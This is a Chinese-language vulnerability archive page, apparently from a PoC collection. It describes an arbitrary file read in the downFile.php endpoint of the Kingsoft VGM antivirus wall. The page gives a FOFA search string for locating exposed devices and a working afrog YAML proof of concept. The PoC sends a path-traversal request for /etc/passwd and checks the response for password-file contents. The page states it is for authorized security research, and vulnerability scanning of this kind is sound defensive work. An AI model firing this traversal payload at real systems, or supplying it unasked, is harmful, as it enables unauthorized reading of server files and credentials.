---
title: 'kongsoft-vgm-antivirus-wall-rce: 金山 VGM防毒墙 downFile.php 任意文件读取'
cve: ''
severity: 高危
type: ''
vendor: ''
product: kongsoft vgm antivirus wall
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kongsoft-vgm-antivirus-wall-rce.yaml
biupoc_url: https://poc.biu.life/ti/9ECU2-Dr2zbZ4wOAQyci9f4tDI35wHQg1WY5wI1aH66Cy431Q61UJ2zddxcjfktGmH7Aw2VWgtp-KzUGSt3R9If15XKMKHDZuopioV1q4XH0cZlPBhcr5QKMZAdMZ3psm-SvHuDws6ML7vudl8fW
references:
- https://www.saury.net/1528.html
- https://www.ddpoc.com/DVB-2023-4073.html
- https://avd.aliyun.com/detail?id=AVD-2023-1657433
- https://s4e.io/tools/kingsoft-vgm-antivirus-arbitrary-file-read
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E9%87%91%E5%B1%B1-V8-%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F-downfile.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E9%87%91%E5%B1%B1/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20downfile.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://github.com/Threekiii/Awesome-POC
---

# kongsoft-vgm-antivirus-wall-rce: 金山 VGM防毒墙 downFile.php 任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9ECU2-Dr2zbZ4wOAQyci9f4tDI35wHQg1WY5wI1aH66Cy431Q61UJ2zddxcjfktGmH7Aw2VWgtp-KzUGSt3R9If15XKMKHDZuopioV1q4XH0cZlPBhcr5QKMZAdMZ3psm-SvHuDws6ML7vudl8fW) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：kongsoft vgm antivirus wall
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

金山 VGM防毒墙 downFile.php文件存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器任意文件fofa: "金山VGM"

## PoC

```yaml
id: kongsoft-vgm-antivirus-wall-rce

info:
  name: 金山 VGM防毒墙 downFile.php 任意文件读取
  author: zan8in
  severity: high
  verified: false
  description: |-
    金山 VGM防毒墙 downFile.php文件存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器任意文件
    fofa: "金山VGM"
  tags: kingsoft,fileread
  created: 2023/10/13

rules:
  r0:
    request:
      method: GET
      path: /downFile.php?filename=../../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_kongsoft-vgm-antivirus-wall-rce-金山-vgm防毒墙-downfile-php-任意文件读取.yaml`](../../pocs/2025/2025_kongsoft-vgm-antivirus-wall-rce-金山-vgm防毒墙-downfile-php-任意文件读取.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kongsoft-vgm-antivirus-wall-rce.yaml
- https://www.saury.net/1528.html
- https://www.ddpoc.com/DVB-2023-4073.html
- https://avd.aliyun.com/detail?id=AVD-2023-1657433
- https://s4e.io/tools/kingsoft-vgm-antivirus-arbitrary-file-read
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E9%87%91%E5%B1%B1-V8-%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F-downfile.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E9%87%91%E5%B1%B1/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20downfile.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://github.com/Threekiii/Awesome-POC
